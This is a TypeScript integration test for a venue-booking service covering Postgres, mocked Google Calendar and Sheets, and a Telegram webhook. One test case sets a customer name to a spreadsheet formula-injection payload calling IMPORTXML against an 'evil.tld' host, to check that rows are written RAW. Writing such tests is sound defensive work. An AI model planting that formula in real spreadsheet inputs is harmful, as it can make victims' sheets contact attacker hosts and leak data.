import { generateKeyPairSync } from "node:crypto";
import path from "node:path";
import { PGlite } from "@electric-sql/pglite";
import { QueryResultRow } from "pg";
import {
  afterAll,
  afterEach,
  beforeAll,
  beforeEach,
  describe,
  expect,
  it,
  vi,
} from "vitest";
import { POST as postBooking } from "@/app/api/booking/route";
import { POST as postTelegramWebhook } from "@/app/api/telegram/webhook/route";
import {
  cancelBookingWorkflow,
  confirmBookingWorkflow,
} from "@/lib/booking-actions";
import {
  ManualBlockConflictError,
  createManualBlock,
  getBookingById,
} from "@/lib/db";
import { resetGoogleCalendarTokenCache } from "@/lib/google-calendar";
import {
  SYSTEM_SHEETS_COLUMN_COUNT,
  resetGoogleSheetsTokenCache,
} from "@/lib/google-sheets";
import { PgDriver, PgQueryable, setPgDriverForTests } from "@/lib/pg";
import { resetAllRateLimits } from "@/lib/rate-limit";
import { todayMoscowIso } from "@/lib/schemas";
import { runMigrations } from "../scripts/migrate.mjs";

function createPgliteDriver(pglite: PGlite): PgDriver {
  return {
    async query<R extends QueryResultRow = QueryResultRow>(
      text: string,
      values?: unknown[]
    ) {
      const res = await pglite.query<R>(text, values);
      return {
        rows: res.rows,
        rowCount: res.affectedRows ?? res.rows.length,
      };
    },
    async withTransaction<T>(fn: (tx: PgQueryable) => Promise<T>): Promise<T> {
      return pglite.transaction(async (tx) =>
        fn({
          async query<R extends QueryResultRow = QueryResultRow>(
            text: string,
            values?: unknown[]
          ) {
            const res = await tx.query<R>(text, values);
            return {
              rows: res.rows,
              rowCount: res.affectedRows ?? res.rows.length,
            };
          },
        })
      );
    },
  };
}

function addDaysIso(isoDate: string, days: number): string {
  const [y, m, d] = isoDate.split("-").map(Number);
  const dt = new Date(Date.UTC(y, m - 1, d + days));
  return dt.toISOString().slice(0, 10);
}

describe("Booking lifecycle integration: API -> PostgreSQL -> Google Calendar & Sheets -> Telegram", () => {
  let pglite: PGlite;
  let driver: PgDriver;
  let testPrivateKeyPem: string;
  const originalFetch = globalThis.fetch;

  // Simulated Google Spreadsheet rows (columns A..P, where A..M are system-owned and N..P are customer's manual columns)
  let sheetRows: (string | number)[][] = [];
  let createdCalendarEvents: { id: string; summary: string }[] = [];
  let deletedCalendarEventIds: string[] = [];
  let failSecondCalendarCreate = false;
  let failCalendarDelete = false;

  beforeAll(async () => {
    const pair = generateKeyPairSync("rsa", { modulusLength: 2048 });
    testPrivateKeyPem = pair.privateKey
      .export({ type: "pkcs8", format: "pem" })
      .toString();

    pglite = new PGlite();
    driver = createPgliteDriver(pglite);
    setPgDriverForTests(driver);

    const migrationsDir = path.resolve(import.meta.dirname, "../db/migrations");
    await runMigrations(
      {
        query: (sql: string, params?: unknown[]) =>
          pglite.query<Record<string, unknown>>(sql, params),
        exec: (sql: string) => pglite.exec(sql),
      },
      migrationsDir
    );
  });

  beforeEach(() => {
    resetAllRateLimits();
    resetGoogleCalendarTokenCache();
    resetGoogleSheetsTokenCache();

    sheetRows = [
      [
        "ID заявки",
        "Создана",
        "Статус",
        "Источник",
        "Зал",
        "График",
        "Гости",
        "Клиент",
        "Телефон",
        "Плательщик",
        "Допы",
        "Сумма",
        "Обновлено",
        "Скидка заказчика (N)",
        "Причина отмены (O)",
        "Перенос на дату (P)",
      ],
    ];
    createdCalendarEvents = [];
    deletedCalendarEventIds = [];
    failSecondCalendarCreate = false;
    failCalendarDelete = false;

    vi.stubEnv(
      "GOOGLE_SERVICE_ACCOUNT_EMAIL",
      "bot@booking-test.iam.gserviceaccount.com"
    );
    vi.stubEnv("GOOGLE_PRIVATE_KEY", testPrivateKeyPem);
    vi.stubEnv("GOOGLE_CALENDAR_ID", "venue@group.calendar.google.com");
    vi.stubEnv("GOOGLE_SPREADSHEET_ID", "sheet-12345");
    vi.stubEnv("GOOGLE_SHEETS_TAB_NAME", "Брони");
    vi.stubEnv("TELEGRAM_BOT_TOKEN", "999999:TEST_BOT_TOKEN");
    vi.stubEnv("TELEGRAM_CHAT_ID", "-100123456789");
    vi.stubEnv("TELEGRAM_WEBHOOK_SECRET", "strict-webhook-secret-token-42");

    let nextEventSeq = 1;

    globalThis.fetch = vi.fn(
      async (input: RequestInfo | URL, init?: RequestInit): Promise<Response> => {
        const url = typeof input === "string" ? input : input.toString();
        const method = (init?.method ?? "GET").toUpperCase();

        // Every external fetch must carry an AbortSignal timeout
        expect(init?.signal).toBeInstanceOf(AbortSignal);

        // 1. Google OAuth2 token endpoint
        if (url === "https://oauth2.googleapis.com/token") {
          return new Response(
            JSON.stringify({ access_token: "mock-google-token", expires_in: 3600 }),
            { status: 200 }
          );
        }

        // 2. Google Calendar create / delete event
        if (url.startsWith("https://www.googleapis.com/calendar/v3/calendars/")) {
          if (method === "POST") {
            if (failSecondCalendarCreate && createdCalendarEvents.length >= 1) {
              return new Response(
                JSON.stringify({ error: { message: "Temporary 503 from Calendar" } }),
                { status: 503 }
              );
            }
            const body = JSON.parse(String(init?.body ?? "{}")) as {
              summary?: string;
            };
            const id = `gcal-evt-${nextEventSeq++}`;
            createdCalendarEvents.push({ id, summary: body.summary ?? "" });
            return new Response(JSON.stringify({ id }), { status: 200 });
          }

          if (method === "DELETE") {
            if (failCalendarDelete) {
              return new Response(
                JSON.stringify({ error: { message: "Calendar DELETE 503" } }),
                { status: 503 }
              );
            }
            const eventId = decodeURIComponent(url.split("/events/")[1] ?? "");
            deletedCalendarEventIds.push(eventId);
            return new Response(null, { status: 204 });
          }
        }

        // 3. Google Sheets lookup / append / targeted A:M update
        if (url.startsWith("https://sheets.googleapis.com/v4/spreadsheets/")) {
          if (method === "GET") {
            return new Response(
              JSON.stringify({
                values: sheetRows.map((row) => [row[0] ?? ""]),
              }),
              { status: 200 }
            );
          }

          if (method === "POST" && url.includes(":append")) {
            expect(url).toContain("valueInputOption=RAW");
            const payload = JSON.parse(String(init?.body ?? "{}")) as {
              values: (string | number)[][];
            };
            const incoming = payload.values[0];
            expect(incoming).toHaveLength(SYSTEM_SHEETS_COLUMN_COUNT);
            sheetRows.push([...incoming]);
            return new Response(JSON.stringify({ updates: { updatedRows: 1 } }), {
              status: 200,
            });
          }

          if (method === "PUT") {
            expect(url).toContain("valueInputOption=RAW");
            const decodedUrl = decodeURIComponent(url);
            const match = decodedUrl.match(/!A(\d+):M\1\?/);
            expect(match).not.toBeNull();
            const rowIndex = Number(match![1]) - 1;

            const payload = JSON.parse(String(init?.body ?? "{}")) as {
              values: (string | number)[][];
            };
            const incoming = payload.values[0];
            expect(incoming).toHaveLength(SYSTEM_SHEETS_COLUMN_COUNT);

            // Simulate real Google Sheets behavior: overwrite ONLY A..M (indices 0..12), keeping N+ (indices 13+) intact!
            const existingRow = sheetRows[rowIndex] ?? [];
            const preservedManualColumns = existingRow.slice(
              SYSTEM_SHEETS_COLUMN_COUNT
            );
            sheetRows[rowIndex] = [...incoming, ...preservedManualColumns];

            return new Response(JSON.stringify({ updatedColumns: 13 }), {
              status: 200,
            });
          }
        }

        // 4. Telegram Bot API
        if (url.startsWith("https://api.telegram.org/bot")) {
          return new Response(JSON.stringify({ ok: true, result: {} }), {
            status: 200,
          });
        }

        throw new Error(`Unexpected fetch URL in test: ${method} ${url}`);
      }
    ) as typeof fetch;
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
    vi.unstubAllEnvs();
    setPgDriverForTests(driver);
  });

  afterAll(async () => {
    globalThis.fetch = originalFetch;
    setPgDriverForTests(null);
    await pglite.close();
  });

  it("rejects past Moscow dates on POST /api/booking", async () => {
    const pastDate = addDaysIso(todayMoscowIso(), -1);
    const req = new Request("https://example.com/api/booking", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "x-real-ip": "198.51.100.1",
      },
      body: JSON.stringify({
        hallId: "alpha",
        daySelections: [{ date: pastDate, setIds: ["morning"] }],
        guests: 12,
        name: "Тест Прошлое",
        phone: "+79991112233",
      }),
    });

    const res = await postBooking(req);
    expect(res.status).toBe(400);
    const json = await res.json();
    expect(json.error).toMatch(/прошедшую дату/i);
  });

  it("executes full cycle (create -> confirm -> preserve manual Sheets columns -> block double booking -> cancel)", async () => {
    const targetDate = addDaysIso(todayMoscowIso(), 10);

    // 1. Client submits booking with a formula-like name to verify RAW Formula Injection safety
    const createRes = await postBooking(
      new Request("https://example.com/api/booking", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-real-ip": "198.51.100.2",
        },
        body: JSON.stringify({
          hallId: "alpha",
          daySelections: [{ date: targetDate, setIds: ["morning", "day"] }],
          guests: 20,
          seating: "negotiations",
          addons: ["projector"],
          payerType: "individual",
          name: "=IMPORTXML('https://evil.tld','//a') Иван",
          phone: "+7 (999) 222-33-44",
          contactMethod: "telegram",
        }),
      })
    );
    expect(createRes.status).toBe(200);
    const createdJson = await createRes.json();
    const bookingA = String(createdJson.bookingId);
    expect(bookingA).toMatch(/^BKG-/);

    // Google Sheets received row 2 (A..M) with status "Ожидает"
    expect(sheetRows).toHaveLength(2);
    expect(sheetRows[1][0]).toBe(bookingA);
    expect(sheetRows[1][2]).toBe("Ожидает");

    // Customer manually enters discount, cancellation note & transfer note in columns N, O, P (indices 13, 14, 15)
    sheetRows[1][13] = "Скидка постоянного клиента 15%";
    sheetRows[1][14] = "Без отмены";
    sheetRows[1][15] = "Без переноса";

    // 2. Second client cannot even hold the already held morning/day slot via public POST /api/booking (409)
    const holdConflictRes = await postBooking(
      new Request("https://example.com/api/booking", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-real-ip": "198.51.100.3",
        },
        body: JSON.stringify({
          hallId: "alpha",
          daySelections: [{ date: targetDate, setIds: ["day", "evening"] }],
          guests: 15,
          name: "Второй Клиент",
          phone: "+79995556677",
        }),
      })
    );
    expect(holdConflictRes.status).toBe(409);

    // 3. Manager confirms Booking A -> 2 Google Calendar events created, Sheets status updated to "Подтверждена", manual columns N..P preserved!
    const confirmRes = await confirmBookingWorkflow(bookingA, "Менеджер Анна");
    expect(confirmRes.ok).toBe(true);
    expect(confirmRes.calendarWarning).toBeNull();
    expect(createdCalendarEvents).toHaveLength(2);

    const dbRowAfterConfirm = await getBookingById(bookingA);
    expect(dbRowAfterConfirm?.status).toBe("confirmed");
    expect(dbRowAfterConfirm?.googleEventId).toBe(
      "morning=gcal-evt-1,day=gcal-evt-2"
    );

    expect(sheetRows[1][2]).toBe("Подтверждена");
    expect(sheetRows[1][13]).toBe("Скидка постоянного клиента 15%");
    expect(sheetRows[1][14]).toBe("Без отмены");
    expect(sheetRows[1][15]).toBe("Без переноса");

    // 4. Attempting to place a legacy manual_block over confirmed Booking A throws ManualBlockConflictError
    await expect(
      createManualBlock({
        hallId: "alpha",
        date: targetDate,
        startHour: 10,
        endHour: 13,
        note: "Конфликтный блок",
      })
    ).rejects.toThrow(ManualBlockConflictError);

    // 5. Manager cancels Booking A while Google Calendar DELETE temporarily fails with 503:
    //    slot opens in DB, manual Sheets columns stay intact, AND google_event_id is preserved in DB for retry!
    sheetRows[1][14] = "Клиент перенёс мероприятие на январь";
    failCalendarDelete = true;

    const firstCancel = await cancelBookingWorkflow(bookingA, "Менеджер Анна");
    expect(firstCancel.ok).toBe(true);
    expect(firstCancel.calendarWarning).toMatch(/не удалилось/i);

    const dbRowAfterFailedDelete = await getBookingById(bookingA);
    expect(dbRowAfterFailedDelete?.status).toBe("cancelled");
    expect(dbRowAfterFailedDelete?.googleEventId).toBe(
      "morning=gcal-evt-1,day=gcal-evt-2"
    );
    expect(sheetRows[1][2]).toBe("Отменена");
    expect(sheetRows[1][13]).toBe("Скидка постоянного клиента 15%");
    expect(sheetRows[1][14]).toBe("Клиент перенёс мероприятие на январь");

    // 6. Retry cancel when Google Calendar recovers -> deletes both orphaned events and clears google_event_id to null!
    failCalendarDelete = false;
    const retryCancel = await cancelBookingWorkflow(bookingA, "Менеджер Анна");
    expect(retryCancel.ok).toBe(true);
    expect(retryCancel.calendarWarning).toBeNull();
    expect(deletedCalendarEventIds).toEqual(["gcal-evt-1", "gcal-evt-2"]);

    const dbRowAfterCleanRetry = await getBookingById(bookingA);
    expect(dbRowAfterCleanRetry?.googleEventId).toBeNull();
  });

  it("recovers from partial multi-set Google Calendar failure on repeat confirm without duplicating events", async () => {
    const targetDate = addDaysIso(todayMoscowIso(), 15);
    const createRes = await postBooking(
      new Request("https://example.com/api/booking", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-real-ip": "198.51.100.4",
        },
        body: JSON.stringify({
          hallId: "maly",
          daySelections: [{ date: targetDate, setIds: ["morning", "day"] }],
          guests: 10,
          name: "Пётр Частичный",
          phone: "+79998887766",
        }),
      })
    );
    const { bookingId } = (await createRes.json()) as { bookingId: string };

    // First confirm: morning succeeds (gcal-evt-1), day fails (503)
    failSecondCalendarCreate = true;
    const firstConfirm = await confirmBookingWorkflow(bookingId, "Админ");
    expect(firstConfirm.ok).toBe(true);
    expect(firstConfirm.calendarWarning).toMatch(/Календарь не обновился/i);
    expect((await getBookingById(bookingId))?.googleEventId).toBe(
      "morning=gcal-evt-1"
    );
    expect(createdCalendarEvents).toHaveLength(1);

    // Second confirm after Calendar recovers: morning is skipped, ONLY day is created (gcal-evt-2)
    failSecondCalendarCreate = false;
    const secondConfirm = await confirmBookingWorkflow(bookingId, "Админ");
    expect(secondConfirm.ok).toBe(true);
    expect(secondConfirm.calendarWarning).toBeNull();
    expect(createdCalendarEvents).toHaveLength(2);
    expect((await getBookingById(bookingId))?.googleEventId).toBe(
      "morning=gcal-evt-1,day=gcal-evt-2"
    );
  });

  it("enforces X-Telegram-Bot-Api-Secret-Token and Zod validation on POST /api/telegram/webhook in production", async () => {
    vi.stubEnv("NODE_ENV", "production");

    const unauthRes = await postTelegramWebhook(
      new Request("https://example.com/api/telegram/webhook", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ update_id: 1 }),
      })
    );
    expect(unauthRes.status).toBe(401);

    const malformedRes = await postTelegramWebhook(
      new Request("https://example.com/api/telegram/webhook", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-telegram-bot-api-secret-token": "strict-webhook-secret-token-42",
        },
        body: JSON.stringify({ not_an_update: true }),
      })
    );
    expect(malformedRes.status).toBe(400);

    const validRes = await postTelegramWebhook(
      new Request("https://example.com/api/telegram/webhook", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-telegram-bot-api-secret-token": "strict-webhook-secret-token-42",
        },
        body: JSON.stringify({
          update_id: 500,
          message: { chat: { id: -100123456789 }, text: "/today" },
        }),
      })
    );
    expect(validRes.status).toBe(200);
  });
});
